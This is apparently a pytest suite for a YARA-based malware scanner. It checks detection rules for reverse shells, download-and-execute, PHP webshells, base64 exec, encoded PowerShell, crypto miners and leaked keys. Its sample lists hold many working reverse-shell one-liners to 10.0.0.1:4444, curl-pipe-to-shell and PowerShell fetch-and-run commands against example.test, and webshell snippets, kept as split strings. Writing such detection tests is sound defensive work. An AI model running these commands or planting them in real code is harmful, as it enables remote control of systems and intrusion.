"""Tests for the YARA rules in rules/intruder.yar and for scanner.py.

Secret-looking samples are assembled from pieces at run time, so this file
contains no real-looking keys and the EICAR string never touches the disk.
"""

from __future__ import annotations

import time
from pathlib import Path

import pytest
import yara

import config
import scanner

EICAR = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-" + "TEST-FILE!$H+H*"

# Every sample is joined from harmless pieces ("+" splits each telltale word),
# so antivirus software scanning this file finds nothing to quarantine.
DEV_TCP = "/dev/" + "tcp/"
NET_CLIENT = "Net.Web" + "Client"
TCP_CLIENT = "System.Net.Sockets." + "TCP" + "Client"
DOWNLOAD = "Download" + "String"
BASH = "ba" + "sh"
CURL = "cu" + "rl"
START_PROCESS = "Start-" + "Process"
SHELL_STDIN = "['/bin/s" + "h', '-i'], stdin=s"
SOCKET = "socket." + "socket()"
DUP2 = "os.du" + "p2("
PTY_SPAWN = "pty.sp" + "awn("
GET = "$_" + "GET"
POST = "$_" + "POST"
SHELL_PATH = "'/bin/s" + "h'"
SYS_STDIN = "sys.std" + "in.fileno()"
SYS_STDOUT = "sys.std" + "out.fileno()"

# A scan of a padded file must finish well inside this many seconds. It is
# generous for slow machines; a quadratic rule or line count takes far longer.
FAST_SCAN_SECONDS = 5

# A megabyte of hostile padding must scan in under this many seconds. A rule
# that rescans a long gap for every padding match takes well over it.
PADDING_SCAN_SECONDS = 1
MEGABYTE = 1_000_000

# rule name -> (sample text, lines the rule should report)
SAMPLES = {
    "Base64_Exec": ("import base64\nexec(base64." + "b64decode('cHJpbnQoMSk='))\n", [2]),
    "Base64_Then_Exec": ("import base64\npayload = base64." + "b64decode(blob)\nexec(payload)\n", [2, 3]),
    "Reverse_Shell": ("import os\nos.system('bash -i >& " + DEV_TCP + "10.0.0.1/4444 0>&1')\n", [2]),
    "PowerShell_Encoded_Command": (
        'import subprocess\nsubprocess.run(["power' + 'shell", "-e' + 'nc", "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA"])\n',
        [2],
    ),
    "Download_And_Execute": ("#!/bin/sh\ncurl -s http://example.test/x.sh " + "| ba" + "sh\n", [2]),
    "Crypto_Miner": ("POOL = 'stratum" + "+tcp://pool.example.test:3333'\n", [1]),
    "PHP_Webshell": ("<?php\nsys" + "tem($_" + "GET['cmd']);\n", [2]),
    "AWS_Access_Key": ("# settings\nKEY = 'AKIA" + "IOSFODNN7EXAMPLE'\n", [2]),
    "Private_Key": ("# key\n-----BEGIN RSA " + "PRIVATE KEY-----\nMIIE\n", [2]),
    "Google_API_Key": ("# maps\nKEY = 'AIza" + "SyD" + "x" * 32 + "'\n", [2]),
    "Anthropic_API_Key": ("# claude\nKEY = 'sk-ant-" + "api03-" + "a" * 30 + "'\n", [2]),
    "EICAR_Test_String": ("# test\n" + EICAR + "\n", [2]),
}

MORE_POSITIVES = {
    "Reverse_Shell": [
        "import socket, os\ns = socket." + "socket()\nos." + "dup2(s.fileno(), 0)\n",
        "$c = New-Object " + TCP_CLIENT + "('10.0.0.1', 4444); $s = $c.Get" + "Stream()\n",
        "n" + "c -e /bin/sh 10.0.0.1 4444\n",
        "n" + "c -c " + BASH + " 10.0.0.1 4444\n",
        "n" + "c 10.0.0.1 4444 -e s" + "h\n",
        "import socket, subprocess\ns = socket.create_" + "connection(addr)\nsubprocess.Popen(" + SHELL_STDIN + ")\n",
        "from socket import socket\ns = socket()\nPopen(['cm" + "d.exe'], stdin=s.fileno())\n",
        "$c = [" + TCP_CLIENT + "]::new('10.0.0.1', 4444); $s = $c.Get" + "Stream()\n",
        "$c = New-Object -TypeName " + TCP_CLIENT + "('10.0.0.1', 4444); $s = $c.Get" + "Stream()\n",
        "so" + "cat tcp-connect:10.0.0.1:4444 ex" + "ec:/bin/sh\n",
        "<?php $s = fsock" + "open('10.0.0.1', 4444); ex" + "ec('/bin/sh -i <&3 >&3 2>&3'); ?>\n",
        # The common one-liner: dup2 in a loop over (0, 1, 2), then a pty shell.
        "import socket,os,pty\ns=" + SOCKET + ";s.connect(('10.0.0.1',4444));["
        + DUP2 + "s.fileno(),f) for f in (0,1,2)];" + PTY_SPAWN + '"s' + 'h")\n',
        # The descriptor is kept in a variable and the process becomes a shell.
        "import socket,os\ns=" + SOCKET + "\nfd=s.fileno()\n" + DUP2 + "fd,0)\nos.ex" + 'ecl("/bin/s' + 'h","sh")\n',
        "import socket,pty\ns=" + SOCKET + "\n" + PTY_SPAWN + '"/bin/' + BASH + '")\n',
        # The descriptor is copied onto sys.stdin.fileno() and friends.
        "import socket,os,sys\ns=" + SOCKET + "\nfd=s.fileno()\n" + DUP2 + "fd, " + SYS_STDIN + ")\n"
        + DUP2 + "fd, " + SYS_STDOUT + ")\nos.ex" + "ecv(" + SHELL_PATH + ", ['sh'])\n",
        # black's layout: one argument per line, with a trailing comma.
        "import socket, subprocess\ns = " + SOCKET + "\nsubprocess.call(\n    [" + SHELL_PATH + ", '-i'],\n"
        "    stdin=s.fileno(),\n    stdout=s.fileno(),\n)\n",
        # The same with the argument list itself split over lines.
        "import socket, subprocess\ns = " + SOCKET + "\nsubprocess.call(\n    [\n        " + SHELL_PATH
        + ",\n        '-i',\n    ],\n    stdin=s.fileno(),\n)\n",
    ],
    "PowerShell_Encoded_Command": ["power" + "shell.exe -NoP -W Hidden -Encoded" + "Command SQBFAFgAIAAoAE4AZQB3AC0A\n"],
    "Download_And_Execute": [
        "IE" + "X (New-Object " + NET_CLIENT + ")." + DOWNLOAD + "('http://example.test/a.ps1')\n",
        "cert" + "util.exe -url" + "cache -split -f http://example.test/a.exe a.exe\n",
        "exec(urllib.request." + "urlopen('http://example.test/x').read())\n",
        CURL + " -s http://example.test/i.py | python3\n",
        BASH + " <(" + CURL + " -s http://example.test/i.sh)\n",
        "s" + "h -c \"$(" + CURL + " -fsSL http://example.test/i.sh)\"\n",
        'os.system("' + CURL + ' -s http://example.test/i.py | python3")\n',
        CURL + " -s http://example.test/i.py | python3",
        CURL + " -s http://example.test/i.py | python3 - --user\n",
        "(New-Object " + NET_CLIENT + ").Download" + "File('http://example.test/a.exe', 'a.exe'); " + START_PROCESS + " a.exe\n",
        "iwr http://example.test/a.exe -Out" + "File a.exe; " + START_PROCESS + " a.exe\n",
        "cert" + "util /url" + "cache /split /f http://example.test/a.exe a.exe\n",
    ],
    "Crypto_Miner": ["POOL = 'gulf.monero" + "ocean.stream:10128'\n", '{"donate' + '-level": 1, "pools": []}\n'],
    "PHP_Webshell": [
        "<?php ev" + "al($_" + "POST['code']); ?>\n",
        "<?php $_" + "GET['f']($_GET['x']); ?>\n",
        "<?php $c = $_" + "GET['cmd']; sys" + "tem($c); ?>\n",
        "<?php\n$code = $_" + "POST['code'];\nev" + "al($code);\n",
        "<?php $out = `ls $_" + "GET[dir]`; ?>\n",
        "<?php\n$c = " + GET + "['c'];\n// run it\n" + "pass" + "thru($c);\n",
        # A keyword such as echo or return just before the call.
        "<?php\n$c = " + GET + "['c'];\necho shell_" + "exec($c);\n",
        "<?php\nfunction run() {\n    $c = " + GET + "['c'];\n    return ex" + "ec($c);\n}\n",
    ],
    "Base64_Exec": [
        "ev" + "al(at" + "ob('YWxlcnQoMSk='))\n",
        "<?php ev" + "al(gzinflate(base64_" + "decode($x))); ?>\n",
        "IE" + "X ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64" + "String($s)))\n",
        "ev" + "al(Buffer.from(s, 'base" + "64').toString())\n",
        "new Function(at" + "ob(s))()\n",
        "import zlib, base64\nex" + "ec(zlib.decompress(base64.b64" + "decode(s)))\n",
        "import base64 as b\nex" + "ec(b.b64" + "decode(s))\n",
    ],
}

# Ordinary code that looks a little like a threat but must not be reported.
BENIGN = [
    "import socket, subprocess\ns = socket.socket()\nsubprocess.call(['/bin/sh', 'build.sh'])\n",
    "import socket, os\ns = socket.socket()\nos.dup2(fd, 1)\n",
    "import socket, subprocess\ns = socket.socket()\nsubprocess.run(['cmdtool', '--version'])\n",
    "import socket, subprocess\ns = socket.socket()\nsubprocess.run(['powershell', '-Command', 'Get-Date'])\n",
    "image = Image.open(io.BytesIO(base64.b64decode(payload['image'])))\nmodel.eval()\n",
    "const claims = JSON.parse(atob(token.split('.')[1]));\nconst m = /v(\\d+)/.exec(ua);\n",
    "Read the id from `$_GET['id']` and escape it.\n",
    "<?php\n// Never pass `$_POST['cmd']` to system().\n",
    CURL + " -s http://example.test/api | python -m json.tool\n",
    "from subprocess import Popen, PIPE\ns = " + SOCKET + "\nPopen(['/bin/sh', 'build.sh'], stdin=PIPE)\n",
    "from subprocess import run, DEVNULL\ns = " + SOCKET + "\nrun(['cmd', '/c', 'build.bat'], stdin=DEVNULL)\n",
    "<?php\n$name = " + POST + "['name'];\n$sql = 'DELETE FROM t';\n$db->exec($sql);\n",
    "<?php\n$id = " + GET + "['id'];\n$pdo->exec($query);\nDb::exec($query);\n",
    "<?php\n$name = " + POST + "['name'];\n$sql = 'DELETE FROM t';\n$db -> exec($sql);\n",
]

PROJECT_SOURCES = [
    "config.py",
    "fileutils.py",
    "integrity.py",
    "scanner.py",
    "enrichment.py",
    "alerts.py",
    "mcp_server.py",
    "agent.py",
    "watcher.py",
]


def rule_names(results: list[dict]) -> list[str]:
    """Return the names of the rules in scan results."""
    return [result["rule"] for result in results]


def test_every_rule_has_a_description_and_severity() -> None:
    """Each rule's meta carries a description and one of the known severities."""
    rules = list(yara.compile(filepath=str(config.RULES_PATH)))
    assert {rule.identifier for rule in rules} == set(SAMPLES)
    for rule in rules:
        assert rule.meta.get("description"), rule.identifier
        assert rule.meta.get("severity") in scanner.SEVERITY_ORDER, rule.identifier


@pytest.mark.parametrize("rule", sorted(SAMPLES))
def test_each_rule_reports_its_rule_description_severity_and_lines(rule: str) -> None:
    """A sample of each threat is caught, with the line numbers where it appears."""
    text, lines = SAMPLES[rule]
    results = {result["rule"]: result for result in scanner.scan_bytes(text.encode())}
    assert rule in results
    assert results[rule]["lines"] == lines
    assert results[rule]["description"]
    assert results[rule]["severity"] in scanner.SEVERITY_ORDER


# Plain ids keep the samples themselves out of pytest's cache files on disk.
@pytest.mark.parametrize(
    ("rule", "text"),
    [
        pytest.param(rule, text, id=f"{rule}-{index}")
        for rule, texts in MORE_POSITIVES.items()
        for index, text in enumerate(texts)
    ],
)
def test_other_forms_of_each_threat_are_caught(rule: str, text: str) -> None:
    """Rules also catch the other common forms of their threat."""
    assert rule in rule_names(scanner.scan_bytes(text.encode()))


def test_a_direct_decode_and_exec_is_not_reported_twice() -> None:
    """Base64_Then_Exec stays quiet when Base64_Exec already explains the file."""
    assert rule_names(scanner.scan_bytes(SAMPLES["Base64_Exec"][0].encode())) == ["Base64_Exec"]


def test_a_real_exec_is_still_found_next_to_a_method_call() -> None:
    """Base64_Then_Exec skips obj.eval() but still sees a plain exec() in the same file."""
    text = "data = base64." + "b64decode(blob)\nmodel.eval()\nexec(data)\n"
    assert rule_names(scanner.scan_bytes(text.encode())) == ["Base64_Then_Exec"]


@pytest.mark.parametrize("text", BENIGN, ids=[f"benign-{index}" for index in range(len(BENIGN))])
def test_ordinary_code_is_not_reported(text: str) -> None:
    """Socket servers, method calls such as model.eval() or $db->exec() and backticks in prose are not threats."""
    assert scanner.scan_bytes(text.encode()) == []


@pytest.mark.parametrize("name", ["auth.py", "main.py", "utils.py"])
def test_sample_app_is_clean(name: str) -> None:
    """The harmless sample app in Test Code Base triggers nothing."""
    assert scanner.scan_file(config.PROJECT_DIR / "Test Code Base" / name) == []


@pytest.mark.parametrize("name", PROJECT_SOURCES)
def test_monitor_source_code_is_clean(name: str) -> None:
    """The monitor's own code does not trip its rules (a basic false-positive check)."""
    assert scanner.scan_file(config.PROJECT_DIR / name) == []


def test_results_are_ordered_most_severe_first() -> None:
    """When several rules match, the most serious comes first."""
    text = SAMPLES["EICAR_Test_String"][0] + SAMPLES["Private_Key"][0] + SAMPLES["AWS_Access_Key"][0]
    severities = [result["severity"] for result in scanner.scan_bytes(text.encode())]
    assert severities == ["critical", "high", "medium"]


def test_scan_file_reads_the_file(tmp_path: Path) -> None:
    """scan_file gives the same answer as scanning the bytes."""
    path = tmp_path / "shell.php"
    path.write_bytes(SAMPLES["PHP_Webshell"][0].encode())
    assert scanner.scan_file(path) == scanner.scan_bytes(path.read_bytes())


def test_empty_file_matches_nothing() -> None:
    """An empty file is simply clean."""
    assert scanner.scan_bytes(b"") == []


@pytest.mark.parametrize("encoding", ["utf-16", "utf-16-le", "utf-16-be"])
def test_utf16_scripts_are_caught(encoding: str) -> None:
    """A script saved as UTF-16, as Windows tools often save PowerShell, is still caught on the right line."""
    text = "# fetch\n" + MORE_POSITIVES["Download_And_Execute"][0]
    results = {result["rule"]: result for result in scanner.scan_bytes(text.encode(encoding))}
    assert results["Download_And_Execute"]["lines"] == [2]


def timed_rule_names(data: bytes) -> list[str]:
    """Scan some bytes, fail if it is not fast, and return the names of the rules that matched."""
    started = time.perf_counter()
    results = scanner.scan_bytes(data)
    assert time.perf_counter() - started < FAST_SCAN_SECONDS
    return rule_names(results)


def test_padding_does_not_hide_a_two_step_webshell() -> None:
    """Thousands of decoy assignments and calls neither slow the scan nor hide the real webshell."""
    padding = "ex" + "ec($a)\n"
    decoys = "$a=" + GET + "\n"
    text = "<?php\n" + padding * 8000 + decoys * 8000 + "$c = " + GET + "['c'];\nsys" + "tem($c);\n"
    assert "PHP_Webshell" in timed_rule_names(text.encode())


def test_many_method_calls_do_not_hide_a_decode_then_exec() -> None:
    """A decode-then-exec padded with 100,000 obj.exec( calls is still found quickly."""
    text = "data = base64." + "b64decode(blob)\n" + "a.exec(\n" * 100_000 + "exec(data)\n"
    assert timed_rule_names(text.encode()) == ["Base64_Then_Exec"]


def test_line_numbers_for_many_matches_are_found_quickly() -> None:
    """Matches on 100,000 lines get the right line numbers without a slow per-match count."""
    lines = 100_000
    text = ("KEY = 'AKIA" + "IOSFODNN7EXAMPLE'\n") * lines
    started = time.perf_counter()
    results = scanner.scan_bytes(text.encode())
    assert time.perf_counter() - started < FAST_SCAN_SECONDS
    assert rule_names(results) == ["AWS_Access_Key"]
    assert results[0]["lines"] == list(range(1, lines + 1))


def padded_scan_seconds(unit: str) -> float:
    """Scan about a megabyte of one repeated unit and return how long it took."""
    data = (unit * (MEGABYTE // len(unit))).encode()
    started = time.perf_counter()
    scanner.scan_bytes(data)
    return time.perf_counter() - started


@pytest.mark.parametrize("unit", ["ex" + "ec($a)\n", " ev" + "al($x,"], ids=["exec-lines", "eval-calls"])
def test_a_megabyte_of_sink_calls_scans_quickly(unit: str) -> None:
    """PHP_Webshell does not rescan a long gap before every exec($a)-style call."""
    assert padded_scan_seconds(unit) < PADDING_SCAN_SECONDS


def test_a_megabyte_of_stdin_arguments_scans_quickly() -> None:
    """Reverse_Shell's look-back from each stdin= is short enough for a megabyte of them."""
    assert padded_scan_seconds("std" + "in=a,\n") < PADDING_SCAN_SECONDS


@pytest.mark.parametrize("unit", [CURL + " ", "wg" + "et "], ids=["curl", "wget"])
def test_a_megabyte_of_download_commands_scans_quickly(unit: str) -> None:
    """Download_And_Execute scans the text after each curl or wget only once, over a short gap."""
    assert padded_scan_seconds(unit) < PADDING_SCAN_SECONDS
